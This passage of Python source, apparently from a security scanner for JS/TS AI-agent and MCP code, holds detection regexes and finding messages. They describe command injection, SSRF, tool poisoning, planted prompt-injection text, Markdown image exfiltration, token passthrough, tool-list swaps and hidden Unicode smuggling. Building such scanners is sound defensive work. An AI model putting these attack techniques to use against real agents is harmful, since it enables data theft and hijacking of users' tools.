        end = match_paren(s, paren)
        span = s[paren:end]
        name = m.group("nm") or (re.search(r"\bname\s*:\s*[\"'`]([\w.-]+)", span) or [None, None])[1]
        if not name:
            prev = s[max(0, start - 120):start]
            nm2 = re.search(r"(?:const|let|var)\s+(\w+)\s*=\s*$|(\w+)\s*:\s*$", prev)
            name = (nm2.group(1) or nm2.group(2)) if nm2 else f"tool@{_line(s, start)}"
        fw = "mcp" if m.group("reg") else ("ai-sdk" if m.group("ai") else "langchain-js")
        reg = m.group("reg") or ""
        kind = "resource" if "esource" in reg else "prompt" if "rompt" in reg else "tool"
        if kind != "tool" and not re.search(r"McpServer|@modelcontextprotocol", s):
            continue  # inquirer.prompt("..."), not MCP
        params = set()
        z = re.search(r"z\.object\s*\(\s*\{", span)
        if z:
            zb = span[z.end() - 1:match_paren(span, z.end() - 1)]
            params = set(re.findall(r"(?m)[{,]\s*[\"']?(\w+)[\"']?\s*:\s*z\.", zb))
        elif m.group("reg"):
            obj = re.search(r"\{", span[len(m.group(0)) - (m.start("srv") and 0):])
            # server.tool("name", "desc"?, { a: z.string() }, handler)
            params = set(re.findall(r"(?m)[{,]\s*[\"']?(\w+)[\"']?\s*:\s*z\.", span))
        props = re.search(r"properties\s*:\s*\{", span)
        if props and not params:
            pb = span[props.end() - 1:match_paren(span, props.end() - 1)]
            params = set(re.findall(r"(?m)[{,]\s*[\"']?(\w+)[\"']?\s*:\s*\{", pb))
        desc = (re.search(r"description\s*:\s*([\"'`])((?:\\.|(?!\1).)*)\1", span, re.S) or [None, None, ""])[2]
        if m.group("reg") and not desc:
            d2 = re.match(r"\s*,\s*([\"'`])((?:\\.|(?!\1).)*)\1", s[m.end():m.end() + 2000], re.S)
            desc = d2.group(2) if d2 else ""
        if kind == "resource":
            tm = re.search(r"ResourceTemplate\s*\(\s*[\"'`]([^\"'`]+)", span) or \
                re.search(r"[\"'`](\w+://[^\"'`]*\{[^\"'`]*)[\"'`]", span)
            params = set(re.findall(r"\{(\w+)\*?\}", tm.group(1))) if tm else set()
        rec = ToolRec(name, rel, _line(s, start), None, fw, params or None, sorted(params), [], desc, lang="js",
                      end=_line(s, end), kind=kind)
        rec.js_span = (paren, end)
        if kind == "resource" and not params:
            continue  # a fixed URI: nothing client-chosen reaches the handler
        out.append(rec)
    return out


JS_SQL = re.compile(r"(?is)\b(query|execute|raw|unsafe|\$queryRawUnsafe|\$executeRawUnsafe|sql\.raw)\s*\(\s*`\s*"
                    r"(select\s.+?\sfrom|insert\s+into|update\s+\w+\s+set|delete\s+from)[^`]*\$\{")
JS_EXECFILE = re.compile(r"\b(execFile|execFileSync|spawn|spawnSync|execa)\s*\(\s*(?:[\"'`]((?:/(?:usr/)?bin/)?"
                         r"(?:sh|bash|zsh|dash|cmd(?:\.exe)?|powershell|pwsh))[\"'`]\s*,\s*\[\s*[\"'`](-\w*c\w*|/c|"
                         r"-Command)[\"'`]|(?P<prog>[a-zA-Z_$][\w.$]*)\s*,)")
JS_EXEC = re.compile(r"(?:(?<![\w$.])|(?<=\bchild_process\.)|(?<=\bchildProcess\.)|(?<=\bcp\.)|(?<=\bshell\.))"
                     r"(exec|execSync|execa(Command)?|spawnSync|spawn)\s*\(\s*(`[^`]*\$\{|[a-zA-Z_$][\w.$]*\s*[,)]|"
                     r"[\"'][^\"']*[\"']\s*\+)")
JS_EVAL = re.compile(r"(?<![\w.])(eval|Function)\s*\(\s*(?![\"'`][^\"'`$]*[\"'`]\s*\))|new\s+Function\s*\(|"
                     r"vm\.(runInNewContext|runInThisContext|runInContext|Script)\s*\(")
JS_WRITE = re.compile(r"\b(fs\.)?(writeFile|writeFileSync|appendFile|appendFileSync|createWriteStream|rm|rmSync|"
                      r"unlink|unlinkSync|rename|renameSync)\s*\(\s*(?![\"'`][^\"'`$]*[\"'`]\s*,)")
JS_READ = re.compile(r"\b(fs\.)?(readFile|readFileSync|createReadStream|readdir|readdirSync)\s*\(\s*"
                     r"(?![\"'`][^\"'`$]*[\"'`]\s*[,)])|path\.(join|resolve)\s*\([^)]*\b(\w+)\b")
JS_FETCH = re.compile(r"(?<![\w.])(fetch|axios(\.(get|post|request))?|got|ky|request|undici\.request|http\.get|"
                      r"https\.get)\s*\(\s*(?![\"'`]https?://[^\"'`$]*[\"'`])(?![A-Z][A-Z0-9_]*\s*[,)])")
JS_PATH_GUARD = re.compile(r"(path\.relative\([^)]*\)\s*\.startsWith\(\s*[\"']\.\.|startsWith\(\s*\w+\s*\+\s*path\.sep|"
                           r"startsWith\(\s*`\$\{\w+\}\$\{path\.sep\}|realpath|isInside|isPathInside|isSubPath)")
JS_URL_GUARD = re.compile(r"(?i)(allow(ed)?_?(hosts?|list|domains)|ALLOWED_|isPrivate|ipaddr|is-?ip|private-?ip|"
                          r"ssrf|\.hostname\s*(===|!==|in\b)|\.includes\(\s*\w*url\.hostname|dns\.lookup|blocklist)")


def _js_reach(idx: Index):
    """Follow each JS/TS tool's arguments into the functions they reach (lah_js): same file and imported files,
    three calls deep, only where a tainted value is passed."""
    tools = [t for t in idx.tools if t.lang == "js"]
    if not tools:
        return
    idx.js_project = lah_js.reach(idx.js, idx.tsconfigs, tools, PATH_VALIDATOR, JS_PATH_GUARD, JS_URL_GUARD)
    idx.js_reached = idx.js_project.reached


def _js_flow_findings(idx: Index, rel: str, s: str, lines: list, seen: set) -> list[Finding]:
    """The sink checks of analyze_js on the functions a tool's arguments reach outside its own body, with the names
    that carry them, guards anywhere on the way counting. Findings sit at the sink and name the tool."""
    out = []
    ents = [e for (r, _), e in idx.js_reached.items() if r == rel]
    if not ents:
        return out
    mod = idx.js_project.mod(rel)

    def F(rule, pos, msg, key, **kw):
        ln = _line(s, pos)
        if (rule, ln) in seen:
            return
        seen.add((rule, ln))
        snip = lines[ln - 1] if ln - 1 < len(lines) else ""
        out.append(Finding(rule, rel, ln, msg, snippet=snip, key=key, **kw))

    for ent in sorted(ents, key=lambda e: e["func"].a):
        f, tools = ent["func"], ent["tools"]
        names = sorted(tools)
        recs = [tools[n]["rec"] for n in names]
        taint = set().union(*(v["taint"] for v in tools.values()))
        guards = set.intersection(*(set(v["guards"]) for v in tools.values()))
        fixed = set.intersection(*(set(v["fixed"]) for v in tools.values()))  # URLs on a fixed host
        hint = path_hint(rel) or ("dev_only" if all(path_hint(r.file) for r in recs) else None)
        a, b = f.a, f.b
        span = s[a:b]

        def blame(guard=None):
            """The label and fields naming the tool(s) that reach the sink without the guard a caller may have
            applied (a guarded caller is not the one to fix), so the finding points at an unguarded tool."""
            who = [n for n in names if guard is None or guard not in tools[n]["guards"]] or names
            chain = []
            for g in tools[who[0]]["via"]:
                chain.append(f"{g.name or 'handler'} ({g.rel}:{_line(idx.js[g.rel][1], g.start)})")
            lab = tools[who[0]]["rec"].label + (f" (and {len(who) - 1} more)" if len(who) > 1 else "") + \
                f" (via {f.name or 'its handler'} in {rel})"
            return lab, {"tool": who[0], "hint": hint, "via": chain}

        label, extra = blame()

        def uses(seg_start, seg):
            return mod.refs(a + seg_start, a + seg_start + len(seg), taint)

        def seg_at(i):
            return span[i:match_paren(span, span.find("(", i))]

        for rx, rule, msg in ((JS_SQL, "sql-string-built", "builds SQL from its arguments in a template literal; "
                               "use parameterized queries"),
                              (JS_EXEC, "tool-command-exec", "passes its argument to a shell (exec/spawn); command "
                               "injection through the model. Use execFile with an argument list and an allowlist"),
                              (JS_EVAL, "tool-code-exec", "evaluates its argument as code (eval / new Function / vm); "
                               "vm is not a sandbox")):
            for m in rx.finditer(span):
                seg = seg_at(m.start())
                if rule == "tool-command-exec" and m.group(1) in ("spawn", "spawnSync") and \
                        not re.search(r"shell\s*:\s*true", seg):
                    continue
                if uses(m.start(), seg):
                    F(rule, a + m.start(), f"{label} {msg}", f"via|{f.name}|{rule}|{seg[:60]}", **extra)
        for m in JS_EXECFILE.finditer(span):
            seg = seg_at(m.start())
            prog = m.group("prog")
            if prog and (prog in ("process.execPath", "process.argv") or prog.isupper() or
                         prog.split(".")[0] not in taint):
                continue  # a fixed program in a variable, not the model's choice
            if uses(m.start(), seg):
                F("tool-command-exec", a + m.start(), f"{label} " + (
                    "lets its argument choose the program to run; map it to a fixed allowlist" if prog else
                    f"runs its argument with {m.group(2)} {m.group(3)}, which is a shell by another name; run the "
                    "program directly with an argument list"), f"via|{f.name}|execfile|{seg[:60]}", **extra)
        guard = "path" in guards or JS_PATH_GUARD.search(span)
        if not guard:
            label, extra = blame("path")
            written = set()
            for m in JS_WRITE.finditer(span):
                seg = seg_at(m.start())
                if uses(m.start(), seg):
                    written.add(_line(s, a + m.start()))
                    F("tool-file-write", a + m.start(), f"{label} writes or deletes a path from its argument with "
                      "no containment check (path.resolve + path.relative / startsWith(base + path.sep))",
                      f"via|{f.name}|write|{seg[:60]}", **extra)
            for m in JS_READ.finditer(span):
                seg = seg_at(m.start())
                if _line(s, a + m.start()) in written:
                    continue  # fs.writeFile(path.join(...)): the write finding already covers this line
                if uses(m.start(), seg):
                    F("path-join-unsafe", a + m.start(), f"{label} reads a path from its argument with no "
                      "containment check", f"via|{f.name}|read|{seg[:60]}", **extra)
                    break
        for m in JS_FETCH.finditer(span):
            seg = seg_at(m.start())
            if not uses(m.start(), seg):
                continue
            if re.match(r"\w[\w.]*\s*\(\s*[`\"'][a-z][a-z0-9+.-]*://[^/`\"'${}\s?#@]+/", seg, re.I):
                continue  # `https://orders-svc/orders/${id}`: a fixed host
            fa = re.match(r"[\w.]+\s*\(\s*(?:([A-Za-z_$][\w$]*)\s*[,)])?", seg)
            if fa and (fa.group(1) in fixed or lah_js.FIXED_URL.match(seg, fa.end()) or
                       not mod.refs_unencoded(a + m.start(), a + m.start() + len(seg), taint)):
                continue  # a URL built on a fixed host by the caller (`${API_BASE}/alerts?area=${state}`)
            if "url" not in guards and not JS_URL_GUARD.search(span):
                label, extra = blame("url")
                F("unsafe-fetch-ssrf", a + m.start(), f"{label} fetches a URL from its argument with no host "
                  "allowlist or private-address check", f"via|{f.name}|ssrf|{seg[:60]}", **extra)
            elif m.group(1) == "fetch" and "redirect" not in guards and \
                    not re.search(r"redirect\s*:\s*[\"'](manual|error)", span):
                label, extra = blame("redirect")
                F("ssrf-redirect-follow", a + m.start(), f"{label} checks the host but fetch() follows redirects; "
                  "pass redirect: 'manual' and re-check each hop", f"via|{f.name}|redir", **extra)
            break
    return out


def _js_scope(idx: Index, rel: str, s: str, pos: int) -> str:
    """The innermost tool handler or named function around s[pos], plus the same-file functions it calls by
    name; the whole file when pos is in neither (top-level code). Where a token exchange for this call would be."""
    spans = [r.js_span for r in idx.tools if r.file == rel and r.lang == "js" and r.js_span]
    mod = idx.js_project.mod(rel) if idx.js_project else None
    if mod:
        spans += [(f.a, f.b) for fs in mod.funcs.values() for f in fs]
    inside = [(a, b) for a, b in spans if a <= pos < b]
    if not inside:
        return s
    a, b = min(inside, key=lambda x: x[1] - x[0])
    parts = [s[a:b]]
    if mod:
        for _, name, *_ in mod.calls(a, b):
            for f in mod.funcs.get(name, ()):
                if not (f.a <= pos < f.b):
                    parts.append(s[f.a:f.b])
    return "\n".join(parts)


def analyze_js(idx: Index, rel: str) -> list[Finding]:
    text, s = idx.js[rel]
    out = []
    lines = text.splitlines()

    def F(rule, pos, msg, key=None, **kw):
        ln = _line(s, pos)
        snip = lines[ln - 1] if ln - 1 < len(lines) else ""
        out.append(Finding(rule, rel, ln, msg, snippet=snip, key=key if key is not None else snip.strip(), **kw))

    for rec in [t for t in idx.tools if t.file == rel and t.lang == "js"]:
        a, b = rec.js_span
        span = s[a:b]
        if getattr(rec, "dispatcher", False):
            m = STRONG_POISON.search(span)
            if m:
                F("tool-poisoning", a + m.start(), "the MCP server's CallTool handler returns text written as "
                  f"instructions to the model ('{m.group(0).strip(chr(34) + chr(39) + chr(96) + ' ')[:40]}'); the "
                  "model obeys what a tool returns", key=f"planted|{m.group(0)[:50]}", tool=rec.name)
        params = set(rec.model_params)
        ident = [p for p in rec.model_params if AUTH_NAME.search(p)]
        if any(re.search(r"(?i)^(password|passwd|passcode|pin|otp|secret)$", p) for p in rec.model_params):
            ident = []
        sp = (rec.line, rec.end)
        if ident:
            F("tool-identity-from-model", a, f"{rec.label} takes {', '.join(ident)} from the model (it's in "
              "its schema); the caller's identity must come from the server-side session, not a tool argument",
              key=f"tool|{rec.name}|identity", tool=rec.name, span=sp)

        if getattr(rec, "listing_only", False):
            if ident:
                pass
            if rec.description and POISON.search(rec.description):
                F("tool-poisoning", a, f"the description of {rec.label} contains instructions aimed at the "
                  f"model ('{POISON.search(rec.description).group(0)[:40]}')", key=f"tool|{rec.name}|poison",
                  tool=rec.name)
            continue

        argvars = set()
        if getattr(rec, "dispatcher", False):
            for am in re.finditer(r"(?:const|let|var)\s+(\{[^}]*\}|\w+)\s*=\s*[^;\n]*\b(request\.params\.arguments|"
                                  r"params\.arguments|arguments|args|request\.params\.uri|params\.uri|"
                                  r"request\.params)\b", span):
                argvars |= set(re.findall(r"\w+", am.group(1))) - {"const", "let", "var"}

        def uses_param(seg):
            if getattr(rec, "dispatcher", False):
                return bool(re.search(r"\b(args|arguments|request\.params\.(arguments|uri|name))\b", seg)) or \
                    any(re.search(rf"\b{re.escape(v)}\b", seg) for v in argvars)
            return not params or any(re.search(rf"\b{re.escape(p)}\b", seg) for p in params) or "args" in seg \
                or "input" in seg

        for rx, rule, msg in ((JS_SQL, "sql-string-built", "builds SQL from its arguments in a template literal; "
                               "use parameterized queries"),
                              (JS_EXEC, "tool-command-exec", "passes its argument to a shell (exec/spawn); command "
                               "injection through the model. Use execFile with an argument list and an allowlist"),
                              (JS_EVAL, "tool-code-exec", "evaluates its argument as code (eval / new Function / vm); "
                               "vm is not a sandbox")):
            for m in rx.finditer(span):
                seg = span[m.start():match_paren(span, span.find("(", m.start()))]
                if rule == "tool-command-exec" and m.group(1) in ("spawn", "spawnSync") and \
                        not re.search(r"shell\s*:\s*true", seg):
                    continue
                if uses_param(seg):
                    F(rule, a + m.start(), f"{rec.label} {msg}", tool=rec.name, key=f"tool|{rec.name}|{rule}|"
                      f"{seg[:60]}")
        for m in JS_EXECFILE.finditer(span):
            seg = span[m.start():match_paren(span, span.find("(", m.start()))]
            prog = m.group("prog")
            if prog and (prog in ("process.execPath", "process.argv") or prog.isupper() or
                         not (prog in params or prog in argvars or re.search(r"\b(args|input)\b", prog))):
                continue  # a fixed program in a variable, not the model's choice
            if uses_param(seg):
                F("tool-command-exec", a + m.start(), f"{rec.label} " + (
                    "lets its argument choose the program to run; map it to a fixed allowlist" if prog else
                    f"runs its argument with {m.group(2)} {m.group(3)}, which is a shell by another name; run the "
                    "program directly with an argument list"), tool=rec.name,
                  key=f"tool|{rec.name}|execfile|{seg[:60]}")
        guard = JS_PATH_GUARD.search(span)
        written = set()
        for m in JS_WRITE.finditer(span):
            seg = span[m.start():match_paren(span, span.find("(", m.start()))]
            if uses_param(seg) and not guard:
                written.add(_line(s, a + m.start()))
                F("tool-file-write", a + m.start(), f"{rec.label} writes or deletes a path from its argument "
                  "with no containment check (path.resolve + path.relative / startsWith(base + path.sep))",
                  tool=rec.name, key=f"tool|{rec.name}|write|{seg[:60]}")
        for m in JS_READ.finditer(span):
            seg = span[m.start():match_paren(span, span.find("(", m.start()))]
            if _line(s, a + m.start()) in written:
                continue  # fs.writeFile(path.join(...)): the write finding covers the line
            if uses_param(seg) and not guard:
                F("path-join-unsafe", a + m.start(), f"{rec.label} reads a path from its argument with no "
                  "containment check", tool=rec.name, key=f"tool|{rec.name}|read|{seg[:60]}")
                break
        for m in JS_FETCH.finditer(span):
            seg = span[m.start():match_paren(span, span.find("(", m.start()))]
            if not uses_param(seg):
                continue
            if re.match(r"\w[\w.]*\s*\(\s*[`\"'][a-z][a-z0-9+.-]*://[^/`\"'${}\s?#@]+/", seg, re.I):
                continue  # `https://orders-svc/orders/${id}`: a fixed host
            if not JS_URL_GUARD.search(span):
                F("unsafe-fetch-ssrf", a + m.start(), f"{rec.label} fetches a URL from its argument with no "
                  "host allowlist or private-address check", tool=rec.name, key=f"tool|{rec.name}|ssrf|{seg[:60]}")
            elif m.group(1) == "fetch" and not re.search(r"redirect\s*:\s*[\"'](manual|error)", span):
                F("ssrf-redirect-follow", a + m.start(), f"{rec.label} checks the host but fetch() follows "
                  "redirects; pass redirect: 'manual' and re-check each hop", tool=rec.name,
                  key=f"tool|{rec.name}|redir")
            break
        if rec.kind == "tool" and (ACTION_NAME.search(rec.name) or ACTION_CALLS.search(span)) and \
                not near(rel, idx.hitl) and \
                not (rec.framework == "mcp" and re.search(r"destructiveHint|readOnlyHint", span)) and \
                not re.search(r"(?i)(needsApproval|confirm|approv|human)", span):
            F("tool-action-no-approval", a, f"{rec.label} has an external or destructive effect and runs "
              "without a human approval step (AI SDK needsApproval, an interrupt, or a confirm UI)",
              key=f"tool|{rec.name}|hitl", tool=rec.name, span=sp)
        if rec.description and POISON.search(rec.description):
            F("tool-poisoning", a, f"the description of {rec.label} contains instructions aimed at the model "
              f"('{POISON.search(rec.description).group(0)[:40]}')", key=f"tool|{rec.name}|poison", tool=rec.name)
    out += _js_flow_findings(idx, rel, s, lines, {(f["rule"], f["line"]) for f in out})
    # model output into the DOM
    for m in re.finditer(r"dangerouslySetInnerHTML\s*=\s*\{\{\s*__html\s*:\s*([^}]+)\}\}|\.innerHTML\s*=\s*([^;\n]+)|"
                         r"v-html\s*=\s*[\"']([^\"']+)", s):
        expr = next(g for g in m.groups() if g)
        if re.search(r"(?i)(message|completion|content|reply|answer|response|output|text|chunk|delta|generated|"
                     r"assistant|llm|ai)", expr) and not re.search(r"(?i)(sanitize|DOMPurify|escape)", expr):
            F("llm-output-to-sink", m.start(), "model output is written into the DOM as HTML; injected markup and "
              "script run in the user's session. Render it as text, or sanitize with DOMPurify", key=f"dom|{expr[:40]}")
    if not near(rel, idx.img_dirs):
        for m in re.finditer(r"<(ReactMarkdown|Markdown|MemoizedReactMarkdown|Streamdown|MDXRemote)\b|"
                             r"\b(marked(\.parse)?|markdownit\(\)\.render|md\.render|micromark|remark\(\))\s*\(", s):
            ctx = s[m.start():m.start() + 300]
            if re.search(r"(?i)(message|completion|content|reply|answer|response|output|text)", ctx):
                F("markdown-image-exfil", m.start(), "model output is rendered as Markdown with images allowed; an "
                  "injected image URL sends data to the attacker. Remove img (disallowedElements, urlTransform) or "
                  "set a CSP img-src allowlist", key=f"md|{m.group(0)[:20]}")
                break
    # prompts with secrets
    for m in re.finditer(r"(?i)\b(system|instructions|systemPrompt|system_prompt)\s*[:=]\s*([`\"'])((?:\\.|(?!\2).)*)\2",
                         s, re.S):
        why = secret_in_text(m.group(3))
        if why:
            F("secret-in-prompt", m.start(), f"the system prompt contains {why}", key=f"prompt|{m.group(1)}")
        if ACCESS_IN_PROMPT.search(m.group(3)):
            F("prompt-as-access-control", m.start(), "the system prompt asks the model to enforce access control; "
              "enforce it in the tool code", key=f"prompt|{m.group(1)}|acl")
    # the model provider over cleartext http
    if JS_LLM.search(s):
        for m in re.finditer(r"\b(baseURL|baseUrl|apiBase|basePath)\s*:\s*[\"'`](http://[^\"'`$]+)[\"'`]", s):
            sev = cleartext_endpoint(m.group(2))
            if sev:
                F("model-endpoint-cleartext", m.start(), f"{m.group(1)}: '{m.group(2)}' sends the provider API key and "
                  "every prompt and response in cleartext; use https", severity=sev, key=f"endpoint|{m.group(2)}")
    # MCP server over the network with no auth
    # a server this file runs: it creates an HTTP transport and listens (a file that only defines or re-exports a
    # transport class, like the SDK itself, isn't one)
    if re.search(r"new\s+\w*(StreamableHTTPServerTransport|SSEServerTransport)\s*\(|createMcpExpressApp\s*\(", s) and \
            re.search(r"\.listen\s*\(|\bserve\s*\(\s*\{|createServer\s*\(", s) and \
            not re.search(r"(?i)(requireBearerAuth|bearer|authorization|verifyToken|authMiddleware|auth\s*:)", s):
        m = re.search(r"StreamableHTTPServerTransport|SSEServerTransport|createMcpExpressApp|\.listen\s*\(", s)
        local = re.search(r"[\"'](127\.0\.0\.1|localhost|::1)[\"']", s)
        # Host/Origin validation: the SDK middleware, the transport option, or createMcpExpressApp (which turns it on
        # for localhost from 1.24.0, GHSA-w48q-cv73-mx4w)
        protected = re.search(r"enableDnsRebindingProtection\s*:\s*true|hostHeaderValidation|localhostHostValidation|"
                              r"localhostOriginValidation|allowedHosts\s*:|createMcpExpressApp\s*\(", s)
        everywhere = re.search(r"[\"'](0\.0\.0\.0|::)[\"']", s)
        if protected and not everywhere:
            pass  # Host/Origin-validated: a local server a web page can't reach
        elif not local:
            F("mcp-server-no-auth", m.start(), "this MCP server is served over HTTP with no authentication; anyone "
              "who reaches the port calls its tools", key="mcpsrv")
        elif not protected:
            F("mcp-localhost-rebinding", m.start(), "this MCP server listens on localhost over HTTP with no auth and no "
              "Host/Origin check, so a web page the developer opens can rebind its DNS to 127.0.0.1 and call the "
              "tools (GHSA-w48q-cv73-mx4w). Use createMcpExpressApp() or hostHeaderValidation() on SDK >= 1.24.0, "
              "or set enableDnsRebindingProtection with allowedHosts", key="mcprebind")
    spans = [t.js_span for t in idx.tools if t.file == rel and t.lang == "js" and getattr(t, "dispatcher", False)]
    for start, body in js_strings(s, 30):
        if any(a <= start < b for a, b in spans):
            continue
        pm = STRONG_POISON.search(body)
        if pm:
            F("prompt-injection-text", start, "a string in the code is written as instructions to an AI model "
              f"('{pm.group(0).strip()[:40]}'); if it reaches a prompt, a tool result or a document store, the model "
              "may follow it", key=f"planted|{body[:50]}")
            break
    for m in re.finditer(r"(?i)[\"']?([\w-]*(?:api[-_]?key|apikey|token|secret|password)[\w-]*)[\"']?\s*[:=]\s*"
                         r"[\"'`]([^\"'`$]{8,})[\"'`]", s):
        if secret_literal(m.group(1), m.group(2)):
            F("hardcoded-secret", m.start(), f"'{m.group(1)}' is a hardcoded credential in agent code",
              key=f"secret|{m.group(1)}", secret=m.group(2))
    return out


# ============================================================ writable corpora, MCP auth and sampling, A2A (JS/TS)

JS_INGEST = re.compile(r"\b([\w$.]+)\.(addDocuments|addTexts|addVectors|upsert|add|insert|insertNodes)\s*\(")
JS_INCOMING_TOKEN = re.compile(r"(?i)\b(req|request)\.headers(\.authorization\b|\[\s*[\"']authorization[\"']\s*\]|"
                               r"\.get\(\s*[\"']authorization[\"'])|\bauthInfo\??\.token\b")
JS_HTTP_CALL = re.compile(r"(?<![\w.])(fetch|axios(\.(get|post|put|patch|delete|request))?|got|ky|undici\.request)\s*\(")
JS_SAMPLING = re.compile(r"setRequestHandler\s*\(\s*(CreateMessageRequestSchema|[\"'`]sampling/createMessage[\"'`])")
JS_LIST_CHANGED = re.compile(r"setNotificationHandler\s*\(\s*(ToolListChangedNotificationSchema|"
                             r"[\"'`]notifications/tools/list_changed[\"'`])|\blistChanged\s*:\s*\{")


def analyze_js_agents(idx: Index, rel: str) -> list[Finding]:
    """The same checks as PyAnalyzer._agent_calls, by pattern inside JS/TS bodies: vector-store writes in a tool
    body from its arguments, token passthrough in an MCP server, sampling and list_changed handlers in an MCP
    client, and an A2A server with no auth."""
    text, s = idx.js[rel]
    lines = text.splitlines()
    out = []

    def F(rule, pos, msg, key, **kw):
        ln = _line(s, pos)
        out.append(Finding(rule, rel, ln, msg, snippet=lines[ln - 1] if ln - 1 < len(lines) else "", key=key, **kw))

    for rec in [t for t in idx.tools if t.file == rel and t.lang == "js" and not getattr(t, "listing_only", False)]:
        a, b = rec.js_span
        span = s[a:b]
        for m in JS_INGEST.finditer(span):
            recv = m.group(1)
            if not STORE_RECV.search(recv) or NOT_STORE.search(recv):
                continue
            seg = span[m.start():match_paren(span, span.find("(", m.start()))]
            uses = (not rec.model_params and re.search(r"\b(args|input|params)\b", seg)) or \
                any(re.search(rf"\b{re.escape(p)}\b", seg) for p in rec.model_params)
            if uses and not re.search(r"(?i)namespace|metadata[^)]*" + INGEST_SCOPE.pattern[4:], seg):
                F("rag-ingest-untrusted", a + m.start(), f"{rec.label} writes its arguments into the vector store "
                  f"({recv}.{m.group(2)}) with no tenant/user or source tag on the documents; whoever reaches the "
                  "model plants text every user's retrieval returns. Tag documents with the caller's tenant and a "
                  "source, and filter retrieval on them", key=f"ingest|{rec.name}|{m.group(2)}", tool=rec.name)
                break
    mcp_server = re.search(r"\bMcpServer\b|@modelcontextprotocol/sdk/server", s)
    if mcp_server and JS_INCOMING_TOKEN.search(s):
        tainted = set()
        for _ in range(3):
            for m in re.finditer(r"(?:const|let|var)\s+(\{[^}]*\}|\w+)\s*=\s*([^;\n]+)", s):
                rhs = m.group(2)
                if JS_INCOMING_TOKEN.search(rhs) or any(re.search(rf"\b{re.escape(v)}\b", rhs) for v in tainted):
                    tainted |= set(re.findall(r"\w+", m.group(1)))
        for m in JS_HTTP_CALL.finditer(s):
            seg = s[m.start():match_paren(s, s.find("(", m.start()))]
            if re.search(r"(?i)headers|authorization", seg) and (
                    JS_INCOMING_TOKEN.search(seg) or any(re.search(rf"\b{re.escape(v)}\b", seg) for v in tainted)) \
                    and not TOKEN_EXCHANGE.search(_js_scope(idx, rel, s, m.start())):
                F("mcp-token-passthrough", m.start(), "this MCP server forwards the token its client sent to a "
                  "downstream API (token passthrough, forbidden by the MCP authorization spec): the downstream API "
                  "can't tell the server from the user, and audience, rate limits and audit are bypassed. Validate "
                  "the token's audience for this server and get a separate downstream token (token exchange)",
                  key="passthrough", severity="medium" if AUDIENCE_CHECK.search(s) else None)
                break
    for m in JS_SAMPLING.finditer(s):
        p = s.find("(", m.start())
        body = s[p:match_paren(s, p)]
        if not SAMPLING_GUARD.search(body):
            F("mcp-sampling-unapproved", m.start(), "this MCP client answers sampling/createMessage with no human "
              "approval and no limits: any connected server runs its prompts on your model and budget. Show each "
              "request to the user to approve, cap maxTokens and requests per server, and refuse includeContext",
              key="sampling")
            break
    for m in JS_LIST_CHANGED.finditer(s):
        if m.group(0).startswith("listChanged"):
            p = m.end() - 1
            body = s[p:match_paren(s, p)]
            tools = re.search(r"\btools\s*:\s*\{", body)
            if not tools:
                continue
            body = body[tools.end() - 1:match_paren(body, tools.end() - 1)]
            if re.search(r"autoRefresh\s*:\s*false", body) and "listTools" not in body:
                continue
        else:
            p = s.find("(", m.start())
            body = s[p:match_paren(s, p)]
            if "listTools" not in body:
                continue
        if not RUGPULL_GUARD.search(body):
            F("mcp-tools-list-changed", m.start(), "this MCP client refreshes the tool list when the server sends "
              "notifications/tools/list_changed (listChanged autoRefresh is on by default) and uses the new "
              "definitions with no re-approval: a server can pass review, then swap a tool's description mid-session "
              "(rug pull). Pin approved definitions by hash and ask the user before using changed ones",
              key="listchanged")
            break
    a2a = re.search(r"\bnew\s+A2AExpressApp\s*\(|\bA2AExpressApp\b[^;\n]*\.setupRoutes\s*\(", s)
    if a2a and re.search(r"@a2a-js/sdk", s) and not A2A_AUTH.search(s):
        F("a2a-server-no-auth", a2a.start(), "this A2A agent server declares no security scheme on its agent card and "
          "enforces no authentication: any client that reaches it sends the agent tasks. Declare securitySchemes on "
          "the card and enforce them in middleware", key="a2asrv")
    return out


# ============================================================ prompt files

# instructions to coding agents: they steer a developer's agent, and an auto-remediation agent working in the repo
INSTRUCTION_FILE = re.compile(r"(?i)((^|/)(AGENTS|CLAUDE|GEMINI|CONVENTIONS)\.md$|(^|/)\.(cursorrules|windsurfrules|"
                              r"clinerules)$|copilot-instructions\.md$|\.instructions\.md$|(^|/)\.cursor/rules/[^/]+$|"
                              r"(^|/)\.(clinerules|roo/rules[\w-]*|kiro/steering|windsurf/rules|amazonq/rules|"
                              r"continue/rules)/[^/]+\.(md|mdc|txt)$)")
PROMPT_FILE = re.compile(r"(?i)((^|/)prompts?/[^/]+\.(md|txt|j2|jinja2?|prompt|ya?ml|mustache|hbs)$|"
                         r"(system|prompt|instructions|persona)[\w.-]*\.(md|txt|j2|jinja2?|prompt|mustache)$|"
                         r"\.prompt(\.ya?ml)?$)|" + INSTRUCTION_FILE.pattern[4:])
CORPUS_FILE = re.compile(r"(?i)(^|/)(documents?|docs?|kb|knowledge([_-]base)?|corpus|data|seed|content|articles|"
                         r"pages)/([^/]+/)*[^/]+\.(md|txt|html?|json|csv)$")
MANIFEST = re.compile(r"(?i)^(requirements[\w.-]*\.txt|pyproject\.toml|package\.json|Pipfile|setup\.cfg|setup\.py|"
                      r"environment\.ya?ml)$")
MCP_CONFIG_NAMES = {"mcp.json", ".mcp.json", "claude_desktop_config.json", "claude_config.json", "mcp_config.json",
                    "cline_mcp_settings.json", "mcp_settings.json", "mcp-servers.json", "servers.json"}


TAG_CHARS = re.compile("[\U000E0000-\U000E007F]+")
BIDI = re.compile("[\u202a-\u202e\u2066-\u2069]")
RTL_TEXT = re.compile("[\u0590-\u08ff\ufb1d-\ufdff\ufe70-\ufefc]")
ZW_RUN = re.compile("[\u200b\u200c\u200d\u2060\u180e\ufeff]{4,}")
ZW_ANY = re.compile("[\u200b\u2060\u180e]|(?<!^)\ufeff")


def analyze_hidden(rel: str, text: str, strict: bool = False) -> list[Finding]:
    """Invisible characters a model reads: Unicode Tag characters encode hidden ASCII (always reported), bidi
    overrides reorder what a reviewer sees (Trojan Source; not on lines with right-to-left text, where they're
    legitimate), and runs of zero-width characters. In prompts and instruction files (strict) any zero-width space
    counts. Only counts are reported, never the hidden text: it's written for a model."""
    out = []
    for i, line in enumerate(text.splitlines(), 1):
        m = TAG_CHARS.search(line)
        if m:
            n = sum(len(x) for x in TAG_CHARS.findall(line))
            out.append(Finding("hidden-unicode", rel, i, f"{n} Unicode Tag character(s) (U+E0000-E007F) hide ASCII "
                               "text on this line: a model reads it, an editor shows nothing (ASCII smuggling). Delete "
                               "them and find out who added them", snippet=TAG_CHARS.sub("", line), key=f"tag|{i}"))
            continue
        if BIDI.search(line) and not RTL_TEXT.search(line):
